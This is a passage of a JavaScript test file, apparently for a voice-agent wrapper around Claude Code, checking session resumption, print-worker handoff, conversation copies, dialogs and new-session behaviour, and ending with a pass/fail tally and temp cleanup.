  same([t.claudes.length, t.claude.resumed, t.view.sessionId, t.prints.length, t.lookups.length], [1, s.claude.session, s.claude.session, 0, 1])
  await t.task('go on')
  await until('the task', () => t.claude.ran.includes('go on'))
  await until('its news', () => t.told('done').length > 0)
  same([t.told('NEWS about the worker'), t.told('The worker still has its conversation from before').length > 0], [[], true])
  // The first server is still there. What it does from now on belongs to a session that nobody has.
  same(keptIn(conversationPath), s.claude.session)
})
await act('the print worker has the first task: it goes on with it, and the terminal after it needs no lookup', async () => {
  const conversationPath = keptPath(A, WORK)
  const s = await stage([triable(), { version: '2.1.356', answer: done }], { config: { conversationPath }, start: { resume: true } })
  await s.task('the first task')
  const print = await until('the print worker', () => s.prints.find(({ users }) => users.length > 0))
  same([sessionOf(print).resumed, s.lookups], [A, [A]])
  await until('the trial', () => existsSync(s.trialPath), 4000)
  same(s.claudes[0].resumed, undefined, 'the trial has a session of its own')
  print.finish('done')
  await inTerminal(s)
  same([s.claude.resumed, s.lookups.length, keptIn(conversationPath)], [A, 1, A])
})
await act('the terminal does not come up: the print worker goes on with the same conversation, or with a copy when it is held', async () => {
  for (const [printed, isCopy] of [['conversation free\n', false], ['conversation held\n', true]]) {
    const conversationPath = keptPath(A, WORK)
    const s = await stage({ version: '2.1.356', isMute: true }, {
      passed: '2.1.356', config: { conversationPath, terminal: { startMs: 30 } }, start: { resume: true }, claudeCode: { look: () => printed },
    })
    await until('the news', () => s.told('off until voice is started again').length > 0)
    same(s.claude.resumed, A)
    await s.task('the task')
    const print = await until('the print worker', () => s.prints.find(({ users }) => users.length > 0))
    same([sessionOf(print).resumed, sessionOf(print).isCopy, print.users.map(content), s.lookups.length], [A, isCopy, ['the task'], 2])
    await until('it to be kept', () => keptIn(conversationPath) === (isCopy ? sessionOf(print).created : A))
    await s.dispose()
  }
})
await act('a dialog before it goes on, through the whole talk: the task is done all the same', async () => {
  const conversationPath = keptPath(A, WORK)
  const s = await stage({ version: '2.1.356', asksFirst: true }, { passed: '2.1.356', config: { conversationPath }, start: { resume: true } })
  await inTerminal(s)
  await s.task('the task')
  const print = await until('the print worker', () => s.prints.find(({ users }) => users.length > 0))
  same([print.users.map(content), sessionOf(print).resumed, s.claude.writes, s.claude.decisions], [['the task'], A, [], []])
  await until('the news', () => s.told('asks something there').length === 1)
})
await act('"New session" beside a terminal that has it: that ends, and the new one has nothing of it', async () => {
  const conversationPath = keptPath(A, WORK)
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356', config: { conversationPath }, start: { resume: true } })
  await inTerminal(s)
  await s.task('the task')
  await until('the turn', () => s.claude.turn !== undefined)
  await s.post('/voice-agent/start', {})
  await until('the next terminal', () => s.claudes.length === 2 && s.claude.isReady)
  same([s.claudes[0].over, sessionArgsOf(s.claude), existsSync(conversationPath)], [true, [undefined, false, s.claude.session], false])
})

console.log(`\n${tally.passes} passed, ${tally.failures} failed`)
rmSync(temp, { recursive: true, force: true })
process.exit(tally.failures === 0 ? 0 : 1)
